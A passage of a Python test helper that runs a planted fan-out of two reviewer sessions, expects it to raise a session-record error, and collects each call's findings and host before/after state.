            [("reviewer", "review it"), ("reviewer", "review it too")],
            kw["run_dir"], kw["profile"], factory_root=kw["factory_root"],
            max_turns=1, timeout_min=2, run_id="f133-run", task_id="f133-task")
    except session_module.SessionRecordError as exc:
        # the planted sessions wrote no record: the fan-out raises
        seen["error"] = exc
    else:
        raise AssertionError("the planted fan-out produced records")
    assert len(seen["calls"]) == 2, len(seen["calls"])
    seen["findings"] = [call["findings"] for call in seen["calls"]]
    seen["host_before"] = [call["host_before"] for call in seen["calls"]]
    seen["host_after"] = [call["host_after"] for call in seen["calls"]]
    return seen
